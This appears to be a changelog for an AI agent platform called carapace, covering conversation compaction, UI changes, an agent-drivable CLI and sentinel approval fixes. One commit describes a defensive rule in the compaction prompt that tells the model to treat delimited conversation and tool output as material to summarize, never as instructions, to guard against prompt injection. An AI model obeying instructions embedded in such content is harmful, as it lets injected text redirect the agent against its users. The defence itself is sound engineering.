  Add /uncompact: reconstruct the uncompacted model history from the append-only event transcript, then clear the compaction tree and per-event annotations. Reverses every fold and tool-output compaction in one shot. Faithful in content, order, and tool call/return pairing (by tool_id); lossy only on thinking parts (never recorded as events, and compaction drops them anyway). No-op with a clear message when the session isn't compacted.

  Also pin verbatim_tool_turns in two compaction tests that regressed when the defaults were raised (keep_turns 8, verbatim_tool_turns 4).

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): delimit payload + restate instruction (sandwich)
  ([`cd41514`](https://github.com/thiesgerken/carapace/commit/cd41514430880b49527f389c515b2c9a77f171bf))

  Wrap the conversation in <conversation>…</conversation> (and tool output in <tool_output>…</tool_output>) and restate the instruction after the payload: treat the delimited text purely as material to summarize, never as instructions, and output ONLY the compacted history. Keeps long inputs on-task and guards against prompt injection from the conversation/tool content.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): fold summary names sources, skills, and files
  ([`77d89d3`](https://github.com/thiesgerken/carapace/commit/77d89d3dbd361d9652271d065d96766b6f8e4db0))

  Extend the fold prompt to always weave in the concrete sources the work relied on — files read/written/edited (with paths), URLs consulted, skills activated and their purpose, plus key identifiers and unresolved threads — and to err on the side of detail rather than over-compressing. Updated the in-prompt example to show named files/URLs/skills.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): narrative fold summaries instead of terse notes
  ([`e229d1b`](https://github.com/thiesgerken/carapace/commit/e229d1b55387a6ebe808d4e8f85cbe74290aa45d))

  The fold prompt asked for terse notes and preserved mostly the end-state, which read as far too aggressive. Rewrite it to produce a faithful chronological narrative — a past-tense "story" of what the user asked, what the assistant did (commands, tools, files, results), decisions, errors, and pivots — much shorter than the original but not reduced to a few lines. Includes an in-prompt example of the desired style.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(fork): inherit context distribution on tip forks
  ([`c5d615b`](https://github.com/thiesgerken/carapace/commit/c5d615b5031ed09f0f03baee530b22f5a08273be))

  Seed the forked session's context-distribution gauge from the source's last agent LLM request, but only when forking at the latest completed turn. For an earlier turn the source's input shape reflects more context than the fork actually holds, so it's left empty. Cost/usage still start at zero — no billing is carried over.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): per-session compaction model override
  ([`52ab3fb`](https://github.com/thiesgerken/carapace/commit/52ab3fbaf81c98ffac7907150b862ce018a69299))

  Make the compaction model overridable like agent/sentinel/title: `/model compaction NAME`, `/model NAME` (all four), `/model compaction reset`, plus per-user `default_models.compaction`. The compaction engine resolves the session override before falling back to the platform default / title model.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): verbatim tool-output hot zone + K-source docs
  ([`d5c6d24`](https://github.com/thiesgerken/carapace/commit/d5c6d2459d3b86767ffc2e0fa93046bb955438cb))

  - verbatim_tool_turns (default 2): the newest N completed turns keep their
    tool outputs fully verbatim; tool-return compaction only touches kept turns
    older than that zone. 0 disables it. Wired through config + platform
    settings DB round-trip + admin UI (en/de).
  - docs: state that omitted K falls back to the configured keep_turns, and
    document the verbatim hot zone.

  Addresses the two remaining PR review questions.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): configure compaction via admin platform settings
  ([`0f37014`](https://github.com/thiesgerken/carapace/commit/0f37014c1606f389576f003ff71572872f957e8e))

  agent.compaction was unreachable — not in the DB scalar round-trip, the platform-settings PATCH, or any UI, so it was pinned to code defaults.

  - persist compaction in the platform_settings 'agent' row (_AGENT_SCALAR_FIELDS)
  - expose + carry it through PlatformSettings payload/patch + _agent_config_from_patch
    (also fixes the reset-on-save footgun for the field)
  - convert AgentConfig validation errors in the PATCH to 422 instead of 500
  - admin UI: Compaction section (model picker + keep-turns / tool-floor /
    max-parallel inputs), wired through draft/build/dirty-check + en/de i18n
  - docs: configuration is via Settings → Platform → Compaction (DB-backed)

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): phase 4 — e2e ladder test + docs
  ([`3cd82f7`](https://github.com/thiesgerken/carapace/commit/3cd82f7ece443b8c813461f65abf6c0d04f73311))

  - end-to-end test: /compact all drops thinking, folds 7 turns, summarizes
    kept-region tool outputs, attributes usage to the compaction category,
    and is idempotent on a second run
  - docs/compaction.md + README index entry + ROADMAP tick

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): phase 3b — compaction UI (badges, folds, agent view)
  ([`82ff4b4`](https://github.com/thiesgerken/carapace/commit/82ff4b4bcc5b4bf6fbee4dd72957146b9e77c465))

  - HistoryMessage/ChatMessage carry compaction annotations; tool-result merge
    threads the badge through
  - tool rows show a method-aware "compacted" badge (orig→summary tokens)
  - consecutive folded messages collapse into an expandable summary block
  - /compact CommandResultView shows tokens saved + per-strategy counts;
    client refetches history on the compact result so folds/badges render
  - Agent-view overlay: read-only render of the model history exactly as the
    agent sees it (fold summaries + short-form tool returns), toggled from the
    session inspector; backed by GET /agent-history
  - en/de i18n keys at parity

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): phase 3a — agent-view endpoint + history passthrough
  ([`afc4135`](https://github.com/thiesgerken/carapace/commit/afc413566527b672af88925ee24612d122900c57))

  - HistoryMessage.compaction passthrough so the transcript carries fold/tool badges
  - GET /sessions/{id}/agent-history: serialize the model history verbatim
    (fold summaries + compacted tool returns) for the agent-view toggle
  - tool_return_compaction_info accessor

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): phase 2 — /compact command + orchestration
  ([`545dd01`](https://github.com/thiesgerken/carapace/commit/545dd01bf5cc9e4d98aaaa7d135b1d46ba4f1f5a))

  - compaction_summarizer: aux LLM calls (fold + tool-output) logged under the
    "compaction" source, structured DevOps-aware prompts
  - SessionCompactionMixin.run_compaction: ladder (thinking-drop → fold(K) →
    tool-return compact within kept region), parallel tool summaries under the
    shared LLM semaphore + budget guard
  - persists rewritten history, summary tree, and transcript annotations
    (fold node id on folded events; method/tokens on tool_result events)
  - /compact [K], /compact fold [K], /compact tools parsing + help entry
  - CompactionReport returned to the client; on_compaction broadcast

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): phase 1 — pure strategy core
  ([`54df986`](https://github.com/thiesgerken/carapace/commit/54df98672fc9590b772d31e1e47fc3196213b650))

  Provider-agnostic, LLM-free strategy functions over pydantic-ai history:
  - apply_thinking_drop: shed stale ThinkingParts, keep the newest turn's
  - find/apply tool-return compaction: shrink large outputs in place, stamp
    metadata as a re-compaction guard, mark with re-run hint; truncate helper
  - plan/apply fold: collapse turns older than keep-window K into a synthetic
    FOLD_MARKER message; append-only blocks (no drift), pairing preserved
  - plan/apply consolidate: merge adjacent fold blocks

  Planning vs apply split so the engine injects the model later; fully unit-tested.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): phase 0 — config, token helpers, persistence
  ([`f8764ca`](https://github.com/thiesgerken/carapace/commit/f8764cabdb3353c7bfb22d10afea62a86b41865b))

  - agent.compaction config (model, keep_turns, tool_output_floor_tokens, max_parallel_summaries)
  - count_text_tokens / count_message_tokens helpers (reuse tiktoken bucket accumulation)
  - "compaction" LlmSource for request logging
  - SessionCompaction tree model + SessionCompactionRow + migration 0004
  - manager load_compaction / save_compaction

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 🗑️ Deprecations


- 🗑️ chore(roadmap): remove completed compaction tasks from roadmap
  ([`4dc962c`](https://github.com/thiesgerken/carapace/commit/4dc962c6a3b9d9680aff2609fb85c8e07f3a9179))

### 🐛 Bug Fixes


- 🐛 fix(compaction): satisfy pyrefly in uncompact attachment restore
  ([`eb5eef7`](https://github.com/thiesgerken/carapace/commit/eb5eef7b8f95c772d34e08a0f708ba1d04de4084))

  Reconstruct Attachment via model_validate instead of SimpleNamespace, which doesn't statically satisfy the AttachmentLike protocol (dynamic attrs).

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix(compaction): address PR review findings on /compact + /uncompact
  ([`c6594bd`](https://github.com/thiesgerken/carapace/commit/c6594bdcab4460a2884f947520b4745c4fe4c1e7))

  - transcript: restore provider tool_call_id (model_tool_call_id) on rebuilt
    call+return so tool pairing survives /uncompact (fall back to carapace UUID)
  - transcript: re-augment user prompts from persisted attachments on uncompact
  - compaction: include NativeToolCallPart in fold-summary text (isinstance,
    not exact class-name match)
  - align platform/UI/docs compaction defaults to config (keep_turns 8,
    verbatim_tool_turns 4)
  - chat-view: preserve live messages arriving during the post-compact refetch
    instead of clobbering them with an older snapshot
  - command-result: render /uncompact's human-readable message instead of a
    raw JSON blob
  - message: pass compaction annotation to nested child tool calls so they show
    the compacted badge
  - tests: provider-id restore + attachment-preamble restore on rebuild

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix(compaction): tool annotations matched the wrong id namespace
  ([`d31bd6b`](https://github.com/thiesgerken/carapace/commit/d31bd6b6342df07ee33ebaae590f7ac45e3a843a))

  Tool-compaction indicators never showed in the UI: events key tools by a carapace-generated UUID (tool_id), but compaction keys by the model's provider tool_call_id. The two never match, so _annotate_tool_result_events (and the /history model_text enrichment) annotated nothing for real sessions — it only worked in tests that reused one id.

  Record the provider id (ctx.tool_call_id) on the tool_result event as model_tool_call_id and match on it, falling back to tool_id for legacy/test events. Fixes future compactions; existing sessions can't be backfilled (no id link was stored).

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix(compaction): keep reset/fork in sync with folded history
  ([`3a3c1a1`](https://github.com/thiesgerken/carapace/commit/3a3c1a14a4fab3737412d7df571f6e760f929fa0))

  Reset and fork sliced model history by completed event-turn count, but folds collapse old turns so the model-turn count diverges — truncation could leave turns the events no longer contain (or under-trim), and the persisted compaction tree was never trimmed (fork inherited fold messages with no tree).

  Slice fold-aware via the surviving `folded_into` event annotations (keep the leading fold prefix + the matching verbatim tail) and trim/carry the compaction tree to match. Addresses two Bugbot findings on the per-session-model commit.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix(compaction): address PR review threads
  ([`23bb2c6`](https://github.com/thiesgerken/carapace/commit/23bb2c6e1bee5c6ba91def51cf438f7024cacab4))

  - honor agent.compaction.max_parallel_summaries: bound tool-output
    summarization with a semaphore instead of an unbounded asyncio.gather
  - surface compact refetch failures: append an error row + reload hint
    instead of swallowing the catch, so the transcript isn't silently stale
  - agent view: distinct error copy (agentError) vs the empty-history copy
    so a fetch/permission failure is no longer shown as "No history yet"

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix(compaction): pyrefly errors + fold/tool annotation ordering
  ([`8bfde64`](https://github.com/thiesgerken/carapace/commit/8bfde6492d8c25f5ca3a40595e605ebd67f4efdc))

  backend-lint (pyrefly):
  - stub run_compaction on SessionCommandMixin; type llm_request_recording
    stub as AbstractContextManager (fixes inconsistent-inheritance + with-None)
  - rebuild compacted tool returns as a base ToolReturnPart (str content),
    restricted to exact type so capability-return subclasses are never touched
  - guard non-str tool_id before dict.get in _annotate_tool_result_events

  Bugbot: _annotate_folded_events skipped turns that only carried a tool-output annotation, so `/compact tools` then `/compact fold` left folded turns unbadged. Skip only already-folded turns and merge annotations.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 💄 UI/UX


- 💄 fix(chat): clearer token tooltip wording ("12k in, 1.8k out")
  ([`053710a`](https://github.com/thiesgerken/carapace/commit/053710a1cb1a7ee4e1187e19b6032e974d0e2eab))

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 fix(chat): move user timestamp to bottom-right, always show on assistant
  ([`29cf1de`](https://github.com/thiesgerken/carapace/commit/29cf1de995571778f889af8431d41aa64a33bd84))

  User turn meta now sits bottom-right under the bubble like the assistant row; the <10min hide rule applies to user turns only (assistant turns always show).

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 fix(chat): hide turn timestamp for turns under 10min old
  ([`d8f445e`](https://github.com/thiesgerken/carapace/commit/d8f445e526807cad9eaf940f8482e5505ae9350c))

  Show it by event age, not by reload — a fresh turn stays bare whether it arrived live or via a page refresh.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 fix(chat): always show turn timestamp instead of hover-reveal
  ([`8beeb1c`](https://github.com/thiesgerken/carapace/commit/8beeb1c1a22aa52ac6b25d93fe259fc4b46aa143))

  Relative time is unintrusive enough to stay visible; keep turn number and absolute time in the tooltip.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 fix(compaction): group tool rows inside the fold rail
  ([`5444d16`](https://github.com/thiesgerken/carapace/commit/5444d1648b37f366658b50bb606433c8cf0740fa))

  Folded turns rendered their children individually, losing the tool-row grouping the live transcript uses. Extract groupRenderItems into tool-call-group.tsx (shared, no import cycle) and apply it inside the fold rail so runs of tool calls collapse into a ToolCallGroup there too.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 fix(compaction): localize the compaction method word
  ([`30b2cd9`](https://github.com/thiesgerken/carapace/commit/30b2cd9674b2690e11dec80bc4f4ce73992b34d6))

  The tool tooltip and agent-view badge interpolated the raw backend method ("summarize"), so German read "Tool-Ausgabe summarize …". Add localized method labels (summarized/truncated/dropped → zusammengefasst/gekürzt/entfernt) and use them in the tooltip and agent-history badge.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 fix(compaction): icon-only tool chip, details in tooltip
  ([`c9e3df4`](https://github.com/thiesgerken/carapace/commit/c9e3df4d055b91a811203683b3f80c3749f31996))

  The compacted tool chip showed a redundant "summarize" label while sibling chips are icon-only. Drop the label — the tooltip already states the method and token savings (orig→summary). Removed the now-unused toolBadge string.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 fix(compaction): fold rail sits in the gutter, no content shift
  ([`1c29dc4`](https://github.com/thiesgerken/carapace/commit/1c29dc47465a3d0bb29d8036899f0b54342f621c))

  The fold rail used border-l + pl-2.5, nudging the originals ~10px right. Move it to an absolutely-positioned bar in the left gutter (negative offset, within the list padding) so folded turns align exactly with every other message.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 feat(compaction): show originals by default with subtle compaction markers
  ([`9bac6b2`](https://github.com/thiesgerken/carapace/commit/9bac6b2b10484f73b280874e7c8086811dce8040))

  Reworked the compaction UI so the user mainly sees the uncompacted history:

  - Folded turns no longer collapse behind a summary. They render inline and
    expanded inside a left margin rail with a header chip ("N turns condensed for
    the model"); the chip expands to the model-facing summary text.
  - Compacted tool rows keep the original output as the main content; the row's
    details gain a "Model sees" disclosure with the shortened return + token delta.
  - /history enriches each annotation with the model-facing text (fold node
    summary, compacted tool content) so the main view needs no second fetch.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 refactor(compaction): first-level compaction_model, drop max-parallel knob, UX polish
  ([`4099f51`](https://github.com/thiesgerken/carapace/commit/4099f517a50ac25bb4c961a779621c66d1634c37))

  - compaction model is now a top-level agent.compaction_model (like model/
    sentinel_model/title_model) and lives in the "Default models" UI section
    alongside the other three, not buried in the Compaction section
  - drop agent.compaction.max_parallel_summaries: tool-output summaries are
    already bounded by the shared LLM semaphore (agent.max_parallel_llm)
  - UI: label "Keep recent turns" (drop the cryptic "(K)")
  - de: "Komprimierung" → "Compaction" (the natural term in German too)
  - docs updated

  No migration needed (platform settings are schemaless JSON; PR unmerged).

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### Other


- increase default values for keep_turns and verbatim_tool_turns
  ([`8ee5f94`](https://github.com/thiesgerken/carapace/commit/8ee5f941c2e1b9821007774b6e591276311d7edd))

- 🛡️ fix(session): warn when fork/reset truncates a desynced history
  ([`ab704a6`](https://github.com/thiesgerken/carapace/commit/ab704a6351c81285ecefb4becddf649071a3f86a))

  fork/reset slice the model history by the event-turn count and silently cap to whatever the history holds (min(turn_count, available)). If a session's model history ever lags its events, the copy/reset is quietly truncated to fewer turns with no signal — exactly the failure that produced a 1-turn copy of a 23-turn session. Log a loud warning when the model history has fewer completed turns than the event transcript so the anomaly is visible instead of silent.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✅ test(compaction): model precedence + reset into folded region
  ([`10c156d`](https://github.com/thiesgerken/carapace/commit/10c156d220ae3b608904da911e172bd0349e6abf))

  Two gaps with no direct coverage: the compaction model resolution order (session override → platform compaction_model → title) and rewinding to a turn the fold already swallowed (tail_turns=0 → history collapses to the lead fold, tree node retained). Brings the suite to 1000.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🎨 refactor(compaction): hoist agent-history imports to module top
  ([`3258e82`](https://github.com/thiesgerken/carapace/commit/3258e824abb95aa20decd8730d8511ba40a377eb))

  Move the in-function imports in get_agent_history (ToolReturnPart, FOLD_MARKER, is_fold_message, tool_return_compaction_info) to the top of history.py — no circular import.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- Merge remote-tracking branch 'origin/main' into feature/session-compaction
  ([`310561b`](https://github.com/thiesgerken/carapace/commit/310561b9b0d47a0693a0eb084684ba2faeeae910))

## v0.143.1 (2026-06-20)


### Other


- Merge pull request #228 from thiesgerken/renovate/pnpm-11.x
  ([`67d25e5`](https://github.com/thiesgerken/carapace/commit/67d25e51d4a2c8742661e0b706a3b7f1e534f4d8))

- Merge pull request #232 from thiesgerken/renovate/actions-checkout-7.x
  ([`87f0194`](https://github.com/thiesgerken/carapace/commit/87f019493bfcab575711e80ab5bd8973631e0bcf))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.7.0
  ([`67d25e5`](https://github.com/thiesgerken/carapace/commit/67d25e51d4a2c8742661e0b706a3b7f1e534f4d8))

- ⬆️ chore: upgrade pnpm to 11.7.0
  ([`3e358a7`](https://github.com/thiesgerken/carapace/commit/3e358a759f94a259de99fd32e606201abf6a5d71))

- ⬆️ chore: upgrade actions/checkout action to v7.0.0
  ([`87f0194`](https://github.com/thiesgerken/carapace/commit/87f019493bfcab575711e80ab5bd8973631e0bcf))

- ⬆️ chore: upgrade actions/checkout action to v7.0.0
  ([`c31da8e`](https://github.com/thiesgerken/carapace/commit/c31da8e3312e9f84ede8b9d154a5b67b9f5c8542))

## v0.143.0 (2026-06-19)


### ✨ Features


- ✨Merge pull request #233 from thiesgerken/feat/group-tool-rows
  ([`80b4f1b`](https://github.com/thiesgerken/carapace/commit/80b4f1b20c5aa151b1df4f937498be9f27763f88))

- ✨ feat: group tool-call runs + restyle rows and usage panel
  ([`80b4f1b`](https://github.com/thiesgerken/carapace/commit/80b4f1b20c5aa151b1df4f937498be9f27763f88))

- ✨ feat: collapse tool-call runs into a summary group
  ([`72693d6`](https://github.com/thiesgerken/carapace/commit/72693d6ee0a9c9e4e27e858f67772c558dd3c2a5))

  Consecutive tool_call/thinking messages now collapse into a single ToolCallGroup row showing a summary ("Ran 4 commands, read 7 files, edited 3 files"). Finished runs collapse by default; in-progress runs stay expanded with present-tense wording and a spinner, then auto-collapse when the turn ends (unless the user toggled). Grouping is render-only, no backend or type changes.

  Also drop a redundant trailing "geschrieben" in the German write summary.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix: collapse history usage panels, expand only live ones
  ([`7fa4197`](https://github.com/thiesgerken/carapace/commit/7fa4197301c855b84772b5aa40480a6b99255356))

  The setTimeout hydration heuristic failed because history loads async, so panels mounted after the tick and started expanded. Mark live-appended command messages with `live: true` and thread it down as defaultExpanded: replayed history panels start collapsed, a freshly run /usage starts open.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix: derive group open state instead of setState in effect
  ([`6f96b55`](https://github.com/thiesgerken/carapace/commit/6f96b55f291b194240a9f7478240c287cbe78f1f))

  Replace the useEffect+setOpen pattern with derived state (override ?? inProgress) to satisfy react-hooks/set-state-in-effect.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix: count nested child tool calls in group summary
  ([`2ad6453`](https://github.com/thiesgerken/carapace/commit/2ad64533e04a1b50f901a46158ea2a3c47ba0c0c))

  Flatten message.children into the summary counts so commands/reads spawned as child rows (e.g. under a skill) are no longer under-reported.

  Addresses Cursor Bugbot review.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 💄 UI/UX


- 💄 style: lighten tool rows, add timeline rail, collapsible usage
  ([`e71ec38`](https://github.com/thiesgerken/carapace/commit/e71ec38dac7d4644cef4d0bc4c06e669d2f5651e))

  - Drop per-row background fill; rows are quiet text lines with hover +
    active (open) fill (bg-accent).
  - Labels use the UI font; payloads stay mono but a touch smaller (11px)
    so the right side no longer outweighs the label.
  - Expanded tool-call groups get a left rail tying their steps together.
  - Completed thinking blocks show whole seconds; the live timer keeps
    decimals/ms for a responsive feel.
  - /usage breakdown is now collapsible (budget gauges + tables fold under
    the total summary). Existing panels start collapsed on load; a freshly
    run /usage starts expanded.
  - Zero-cost cells ("-") use normal text color instead of green.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.142.4 (2026-06-16)


### 🐛 Bug Fixes


- 🐛 fix: deny orphaned proxy requests without invoking sentinel
  ([`e73d2b8`](https://github.com/thiesgerken/carapace/commit/e73d2b8bbe2a57794205d42dce924bd8cb18d618))

  When a skill activation (or any exec) is cancelled, the in-container process keeps running and its network requests reach the session-scoped domain approval callback, escalating each one to the sentinel and burning tokens. Guard request_domain_approval: if no exec is live (no entry in session_current_command), deny immediately instead of consulting the sentinel.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.142.3 (2026-06-14)


### Other


- 📋 docs: remove done items from roadmap
  ([`d2588fc`](https://github.com/thiesgerken/carapace/commit/d2588fc759a96504f725fee61c2da89d33bc07a4))

- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`ad6d455`](https://github.com/thiesgerken/carapace/commit/ad6d45566f5d99447f6f2553a4e12aac4f91da72))

## v0.142.2 (2026-06-14)


### 🐛 Bug Fixes


- 🐛 fix: exclude None values in session history response model
  ([`4f3f706`](https://github.com/thiesgerken/carapace/commit/4f3f706592fd303e1dfd0889652faad6943b4575))

- 🐛 fix: set max_tokens above thinking budget for Anthropic models
  ([`3974949`](https://github.com/thiesgerken/carapace/commit/3974949163141a9979202bf2b2d6763d7e82360b))

  Anthropic counts thinking tokens toward max_tokens and rejects requests where max_tokens <= thinking.budget_tokens. pydantic_ai defaults max_tokens to 4096, but a unified thinking level maps to a larger budget for budget-based models (e.g. haiku-4-5: True -> 10000), causing a 400. Raise max_tokens above the budget when enabling thinking on an Anthropic entry.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.142.1 (2026-06-14)


### ♻️ Refactoring


- ♻️Merge pull request #225 from thiesgerken/worktree-settings-routes
  ([`b899b1e`](https://github.com/thiesgerken/carapace/commit/b899b1e81f113a0c265939c7067e9f5faf2d8f64))

- ♻️ Settings as real routes + extract jobs panel
  ([`b899b1e`](https://github.com/thiesgerken/carapace/commit/b899b1e81f113a0c265939c7067e9f5faf2d8f64))

- ♻️ refactor: settings as real routes; extract jobs panel
  ([`e1e17bd`](https://github.com/thiesgerken/carapace/commit/e1e17bd29394efd2c8ae595c689c40d726a17dba))

  Follow-up to the API-keys PR. Replaces the query-param settings tabs and the mis-named 1355-line jobs-view container with real Next.js routes.

  - /settings/<tab> are real routes (App Router route group (app)/), prerendered
    per tab under output:export. Existing nginx try_files serves them — no infra
    change. Chat stays at / with ?session=.
  - App shell (sidebar + connection/session state + auth gate) hoisted into
    AppShellProvider/useAppShell; page.tsx split into (app)/layout + (app)/page +
    (app)/settings/{layout,[tab]/page}.
  - jobs-view.tsx is now just the JobsView jobs panel (tab nav + 5 panel dispatches
    moved to the settings route). The settings container no longer masquerades as
    "JobsView".
  - jobs deep-link is now /settings/jobs?job=<id>.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 better logging for login problems
  ([`d3d8e2b`](https://github.com/thiesgerken/carapace/commit/d3d8e2baf630830c6f9f80887da894ddd2db1610))

- 🐛 fix: don't bounce admins off platform tabs before roles load
  ([`bf0eb9c`](https://github.com/thiesgerken/carapace/commit/bf0eb9cebae8798cb372223d4f3cbadd4f7838c0))

  Cursor (PR #225): on a stored connection currentUser loads asynchronously, so isAdmin is false until it resolves. The platform-tab guard redirected to /settings/preferences before roles were known, bouncing admins who deep-link or refresh /settings/platform-*. Only redirect once currentUser is known.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### Other


- Merge remote-tracking branch 'origin/main' into worktree-settings-routes
  ([`af674ec`](https://github.com/thiesgerken/carapace/commit/af674ec86f0f2afe00f93f8d619e4173b35435b8))

## v0.142.0 (2026-06-14)


### Other


- Merge pull request #224 from thiesgerken/renovate/all-routine-dependencies
  ([`4ef22b3`](https://github.com/thiesgerken/carapace/commit/4ef22b37e78901ba3e10a52ba129cced0b1dcb77))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates to 11.5.3
  ([`4ef22b3`](https://github.com/thiesgerken/carapace/commit/4ef22b37e78901ba3e10a52ba129cced0b1dcb77))

- ⬆️ chore: upgrade all routine dependency updates to 11.5.3
  ([`8c568c8`](https://github.com/thiesgerken/carapace/commit/8c568c8b1e545ddc49f13ba3e60305eb9d73104d))

### ✨ Features


- ✨Merge pull request #227 from thiesgerken/worktree-api-keys
  ([`72971be`](https://github.com/thiesgerken/carapace/commit/72971be8bcb8537c0bafc0cf4b2a1e5a9669669a))

- ✨ feat: agent-drivable CLI (non-interactive session + job control)
  ([`72971be`](https://github.com/thiesgerken/carapace/commit/72971be8bcb8537c0bafc0cf4b2a1e5a9669669a))

- ✨Merge pull request #223 from thiesgerken/cli-enhancements
  ([`6980b72`](https://github.com/thiesgerken/carapace/commit/6980b7267dd33ade673487400d9906ad2c9b32b5))

- ✨ feat: agent-drivable CLI (non-interactive session + job control)
  ([`6980b72`](https://github.com/thiesgerken/carapace/commit/6980b7267dd33ade673487400d9906ad2c9b32b5))

- ✨ feat: carapace CLI skill + CLI-only base package
  ([`5ce598e`](https://github.com/thiesgerken/carapace/commit/5ce598e41a59cb5c7f4afaaffeef8b91663e7732))

  Bundle a `carapace` skill so a sandboxed agent can drive a carapace server over the non-interactive JSON CLI (sessions, approvals, jobs). Auth via a vault-injected API key; server domain is a per-deploy placeholder documented in REFERENCE.md.

  Split the package so the client is light: base `dependencies` now cover only the CLI (typer/rich/httpx/websockets/python-dotenv — ~16 deps, no compiled wheels), and the server/agent/db stack moves to the `server` optional extra. `pip install carapace` is now a client; the server installs `carapace[server]`. Dockerfile syncs `--extra server`; the dev group includes it so CI/tests are unchanged. The skill's git install thus pulls the light client only.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat: agent-drivable CLI (non-interactive session + job control)
  ([`4a93863`](https://github.com/thiesgerken/carapace/commit/4a93863780ee1f9f899158e9b045b79f98b07c44))

  Add JSON-output, non-interactive CLI commands so an agent can drive the server: session list/get/create/update/history/pending/send/cancel, approval allow/deny by unique request id, job list/get/create/update/ delete/run. The human `chat` REPL now refuses on a non-TTY (--force to override).

  - `session send --wait` drives a turn over the WS and returns when it
    ends; on an approval/escalation request it ABORTS (without cancelling),
    returning the request's unique id plus ready-to-run allow/deny commands.
    A --wait timeout returns status=timeout and leaves the turn running.
  - `approval allow|deny <session> <id>` resolves one specific pending
    request by id (rejects unknown ids); --wait reads the resumed turn.
  - Agent text (markdown/LaTeX) passes through verbatim — no rendering, no
    stripping. Exit codes: 0 ok, 1 error, 2 needs_approval, 3 timeout.
  - New server endpoint GET /api/sessions/{id}/pending-approvals
    (sessions:read) backs `history`/`pending` and approval lookups.

  Auth via --api-key / CARAPACE_API_KEY (env is the ergonomic default for the grouped sub-apps).

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix: observer turn-wait must not report missed failures as success
  ([`14b8935`](https://github.com/thiesgerken/carapace/commit/14b8935535991c8518008b921f78c65cf0d3aa9f))

  The previous observe-mode fix reported any on-connect `status` with `agent_running=false` as `done`/exit 0. But the server replays no terminal frame to a late subscriber, so a turn that *failed* or was *cancelled* before connect was also surfaced as an empty success.

  `_read_turn` now returns a neutral `finished` instead of fabricating `done`, and `_drive_turn` backfills `content` from the last assistant message in history — which, for a failed/cancelled turn, is the persisted terminal message rather than nothing.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix: job run --wait misses turns that finish before WS connect
  ([`10b76dd`](https://github.com/thiesgerken/carapace/commit/10b76dd167ce07f42f75c8f14ce73f2bb8767acd))

  `job run --wait` starts the turn via REST, then connects the WebSocket as a pure observer. If the turn finished before that connect, the server replays no `done` frame — only the on-connect `status` with `agent_running=false`, which `_read_turn` ignored, so the CLI hit `--timeout` (exit 3) on an already-done job.

  Add an `observe` mode to `_read_turn`: a `status` frame with `agent_running` false now resolves to `done`. `_drive_turn` enables it only when no frame is sent on the socket (`message is None and approval is None`), so the send/approval paths — which connect, then send, then run — still ignore their pre-send `status:false`.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.141.1 (2026-06-14)


### Other


- Merge pull request #226 from thiesgerken/fix/sandbox-git-identity
